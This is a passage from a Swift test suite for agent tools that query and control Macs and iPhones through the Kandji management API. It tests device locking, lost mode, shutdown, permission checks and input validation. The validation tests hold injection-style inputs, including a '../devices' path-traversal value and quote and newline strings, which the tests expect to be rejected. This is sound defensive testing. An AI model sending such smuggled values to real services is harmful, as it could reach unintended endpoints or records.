                Kandji.Alert(kind: .startup, id: "\($0)", time: $0, what: "com.apple.fake", detail: "", times: 1, on: ["LT-0423"])
            }
            let passed = pace.pass(raised, at: now).map { ServiceAlert(id: $0.id, time: $0.time) }
            if let news = watch.take(passed, for: account, lookBack: Kandji.NewSecurityAlerts().lookBack) { wakes += 1; told += news.count }
        }
        XCTAssertEqual(told, 288, "everything new was told of, once")
        XCTAssertEqual(wakes, 25)
    }

    // MARK: Skills

    /// Agents never see the guides, so what Kandji cannot do, and what its answers leave out, is in each tool's skill.
    func testEachToolsSkillCarriesItsCaveats() throws {
        func skill(_ name: String) throws -> String { try XCTUnwrap(PionCatalogue.entries.first { $0.name == name }).defaultInstructions }
        let caveats: [String: [String]] = [
            "Kandji Detection": ["## Caveats", "Partial Isolation", "Complete Isolation", "newly enrolled", "30,000 records", "everything", "who signed a startup item", "PUP", "once an hour", "reach another Mac"],
            "Kandji Audit": ["## Caveats", "3,000 devices", "Identity activity log", "20 Blueprints", "fleet-records", "Apple's latest", "not that it is on"],
            "Kandji Containment": ["## Isolating a Mac", "Partial Isolation", "Complete Isolation", "Isolate device", "Restore Access", "Endpoint Detection and Response", "macOS 11.5", "## Caveats"],
        ]
        for (name, needed) in caveats { for words in needed { XCTAssertTrue(try skill(name).contains(words), "\(name): \(words)") } }
    }

    // MARK: Containment

    private func sent(_ service: FakeService) -> [URLRequest] { service.requests.filter { $0.httpMethod == "POST" } }

    func testLockingAMacSendsOneCommandAndNeverShowsItsPIN() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("mac-7", name: "LT-0423", serial: "C02XK1ABJG5H"), device("mac-8", name: "LT-0424", serial: "C02XK1ABJG5HX")])
        service.answers["/api/v1/devices/mac-7/action/lock"] = (200, try contract.openAPIResponse("POST", "/devices/mac-7/action/lock", ["PIN": "496406"]))
        let result = try await callTool(containment, "lock-device", #"{"serialNumber":"C02XK1ABJG5H","message":"Call IT"}"#, on: service, in: kandji)
        XCTAssertFalse(result.isError, result.text)
        XCTAssertTrue(result.text.contains("lock LT-0423 (C02XK1ABJG5H)"), result.text)
        XCTAssertTrue(result.text.contains("action-status"), result.text)
        XCTAssertTrue(result.text.contains("PIN"), "it says where the PIN is")
        XCTAssertFalse(result.text.contains("496406"), result.text)
        XCTAssertFalse("\(result.structured ?? [:])".contains("496406"))
        XCTAssertEqual(sent(service).map { $0.url?.path }, ["/api/v1/devices/mac-7/action/lock"])
        let body = try JSONSerialization.jsonObject(with: XCTUnwrap(sent(service).first?.httpBody)) as? [String: String]
        XCTAssertEqual(body, ["Message": "Call IT"])
        for request in service.requests { XCTAssertNoThrow(try contract.validateOpenAPIRequest(request)) }
    }

    /// A command goes only to the one device whose whole serial number was given, and only to a kind that takes it.
    func testNothingIsSentToADeviceNotNamedExactlyOrOfTheWrongKind() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("mac-8", name: "LT-0424", serial: "C02XK1ABJG5HX")])
        let partial = try await callTool(containment, "lock-device", #"{"serialNumber":"C02XK1ABJG5H"}"#, on: service, in: kandji)
        XCTAssertTrue(partial.isError)
        XCTAssertTrue(partial.text.hasPrefix("Nothing was sent"), partial.text)
        for (tool, input) in [("enable-lost-mode", #"{"serialNumber":"C02XK1ABJG5HX","message":"Lost"}"#), ("disable-lost-mode", #"{"serialNumber":"C02XK1ABJG5HX"}"#)] {
            let mac = try await callTool(containment, tool, input, on: service, in: kandji)
            XCTAssertTrue(mac.isError && mac.text.hasPrefix("Nothing was sent"), mac.text)
        }
        try answer(service, "/devices", [device("ios-1", name: "Front desk iPhone", serial: "F2L1", platform: "iPhone", model: "iPhone 15", version: "17.7")])
        for tool in ["disable-remote-desktop", "enable-remote-desktop"] {
            let phone = try await callTool(containment, tool, #"{"serialNumber":"F2L1"}"#, on: service, in: kandji)
            XCTAssertTrue(phone.isError && phone.text.hasPrefix("Nothing was sent"), phone.text)
        }
        XCTAssertTrue(sent(service).isEmpty)
    }

    func testLostModeShutDownAndRemoteDesktopSendTheirOwnCommands() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("ios-1", name: "Front desk iPhone", serial: "F2L1", platform: "iPhone", model: "iPhone 15", version: "17.7")])
        for path in ["enablelostmode", "disablelostmode"] { service.answers["/api/v1/devices/ios-1/action/" + path] = (200, "") }
        let lost = try await callTool(containment, "enable-lost-mode", #"{"serialNumber":"f2l1","message":"Please call","phoneNumber":"+44 20 7946 0000"}"#, on: service, in: kandji)
        XCTAssertFalse(lost.isError, lost.text)
        XCTAssertTrue(lost.text.contains("disable-lost-mode"), lost.text)
        _ = try await callTool(containment, "disable-lost-mode", #"{"serialNumber":"F2L1"}"#, on: service, in: kandji)
        try answer(service, "/devices", [device("mac-7", name: "LT-0423", serial: "C02XK1ABJG5H")])
        for path in ["shutdown", "remotedesktop"] { service.answers["/api/v1/devices/mac-7/action/" + path] = (200, "") }
        for tool in ["shut-down-device", "disable-remote-desktop", "enable-remote-desktop"] {
            let result = try await callTool(containment, tool, #"{"serialNumber":"C02XK1ABJG5H"}"#, on: service, in: kandji)
            XCTAssertFalse(result.isError, result.text)
        }
        XCTAssertEqual(sent(service).map { $0.url?.lastPathComponent }, ["enablelostmode", "disablelostmode", "shutdown", "remotedesktop", "remotedesktop"])
        let desktop = try sent(service).suffix(2).map { try JSONSerialization.jsonObject(with: XCTUnwrap($0.httpBody)) as? [String: Bool] }
        XCTAssertEqual(desktop, [["EnableRemoteDesktop": false], ["EnableRemoteDesktop": true]])
        for request in service.requests { XCTAssertNoThrow(try contract.validateOpenAPIRequest(request), request.url?.path ?? "") }
    }

    func testActionStatusSaysWhichCommandsTheDeviceHasCarriedOut() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("mac-7", name: "LT-0423", serial: "C02XK1ABJG5H")])
        try answer(service, "/devices/mac-7/commands", ["device_id": "mac-7", "commands": ["count": 2, "next": NSNull(), "previous": NSNull(), "results": [
            ["uuid": "u1", "command_type": "DeviceLock", "status": 1, "date_requested": "2026-12-15T09:00:00.133248Z", "date_completed": NSNull(), "error_chain": [Any]()],
            ["uuid": "u2", "command_type": "ShutDownDevice", "status": 4, "date_requested": "2026-12-15T08:00:00.133248Z", "date_completed": "2026-12-15T08:00:05.1Z", "error_chain": [Any]()]]]])
        let result = try await callTool(containment, "action-status", #"{"serialNumber":"C02XK1ABJG5H"}"#, on: service, in: kandji)
        XCTAssertTrue(result.text.contains("\n- DeviceLock: waiting for the device, sent 2026-12-15 09:00:00"), result.text)
        XCTAssertTrue(result.text.contains("\n- ShutDownDevice: failed, sent 2026-12-15 08:00:00, answered 2026-12-15 08:00:05"), result.text)
        checkRequests(service)
    }

    /// The commands are tried on a device no tenant has, so checking a token's permissions changes nothing.
    func testContainmentsCheckAccessTriesItsCommandsOnADeviceThatDoesNotExist() async throws {
        let service = FakeService()
        try answer(service, "/devices", [[String: Any]]())
        service.answers["/api/v1/devices/00000000-0000-0000-0000-000000000000/action/shutdown"] = (403, #"{"detail":"You do not have permission to perform this action."}"#)
        let result = try await callTool(containment, "check-access", "{}", on: service, in: kandji)
        XCTAssertTrue(result.text.contains("✓ Lock Device: allowed"), result.text)
        XCTAssertTrue(result.text.contains("✗ Shutdown: the token may not do this: tick Shutdown"), result.text)
        XCTAssertFalse(sent(service).isEmpty)
        for request in sent(service) { XCTAssertTrue(request.url?.path.contains("/devices/00000000-0000-0000-0000-000000000000/action/") == true, request.url?.path ?? "") }
    }

    func testInputIsCheckedBeforeAnythingIsSent() async throws {
        let service = FakeService()
        for (tool, input) in [("devices", #"{"platform":"macOS"}"#), ("devices", #"{"minimumVersion":"15.6"}"#),
                              ("devices", #"{"platform":"Mac","minimumVersion":"fifteen"}"#), ("devices", #"{"show":"everything"}"#),
                              ("devices", #"{"limit":500}"#), ("devices", #"{"staleDays":0}"#), ("device", "{}"),
                              ("device", #"{"serialNumber":"A","name":"B"}"#), ("device", #"{"serialNumber":"C02\"X"}"#),
                              ("device", #"{"name":"a\nb"}"#), ("compliance", #"{"blueprint":"a\nb"}"#), ("compliance", #"{"limit":0}"#),
                              ("activity", #"{"days":91}"#), ("activity", #"{"limit":501}"#), ("activity", #"{"days":"seven"}"#)] {
            let result = try await callTool(audit, tool, input, on: service, in: kandji)
            XCTAssertTrue(result.isError, "\(tool) \(input)")
        }
        for (tool, input) in [("startup-items", #"{"days":0}"#), ("apps", #"{"serialNumber":"C02\"X"}"#), ("local-users", #"{"limit":0}"#), ("threats", #"{"days":0}"#),
                              ("vulnerabilities", #"{"cve":"../devices"}"#), ("vulnerabilities", #"{"severity":"Awful"}"#)] {
            let result = try await callTool(detection, tool, input, on: service, in: kandji)
            XCTAssertTrue(result.isError, "\(tool) \(input)")
        }
        for (tool, input) in [("lock-device", "{}"), ("lock-device", #"{"serialNumber":""}"#), ("lock-device", #"{"serialNumber":"C02","message":"a\nb"}"#), ("enable-lost-mode", #"{"serialNumber":"F2L1"}"#)] {
            let result = try await callTool(containment, tool, input, on: service, in: kandji)
            XCTAssertTrue(result.isError, "\(tool) \(input)")
        }
        XCTAssertTrue(service.requests.isEmpty)
    }

    func testTheContractRefusesWhatTheReferenceDoesNotDocument() throws {
        func request(_ path: String, method: String = "GET") -> URLRequest {
            var request = URLRequest(url: URL(string: "https://kestrel.api.kandji.io/api/v1" + path)!)
            request.httpMethod = method
            return request
        }
        XCTAssertNoThrow(try contract.validateOpenAPIRequest(request("/devices?limit=300&offset=300&platform=Mac&filevault_enabled=false")))
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/devices?limit=300&pageSize=10")), "The device list pages with limit and offset")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/devices?limit=500")), "At most 300 a request")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/devices?limit=300&platform=macOS")), "The platform is Mac")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/devices")), "limit is required")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/device?limit=1")), "No such path")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/audit/events?sort_by=occurred")), "No such order")
        XCTAssertThrowsError(try contract.validateOpenAPIRequest(request("/devices/mac-7/action/erase", method: "POST")), "Pion never erases a device")
        // An answer naming a field the reference does not give there, or a status outside its list, is refused.
        XCTAssertThrowsError(try contract.openAPIResponse("GET", "/devices", [["filevault_enabled": true]]))
        XCTAssertThrowsError(try contract.openAPIResponse("GET", "/devices", [["user": 5]]))
        XCTAssertThrowsError(try contract.openAPIResponse("GET", "/library/library-items/li-fv/status", ["results": [["status": "OK"]]]))
        XCTAssertNoThrow(try contract.openAPIResponse("GET", "/devices/mac-7/library-items", ["library_items": [["status": "CHANGE_PENDING"], ["status": "DOWNLOADING"]]]))
        XCTAssertThrowsError(try contract.openAPIResponse("GET", "/devices/mac-7/parameters", ["parameters": [["status": "FAILED"]]]))
    }
}
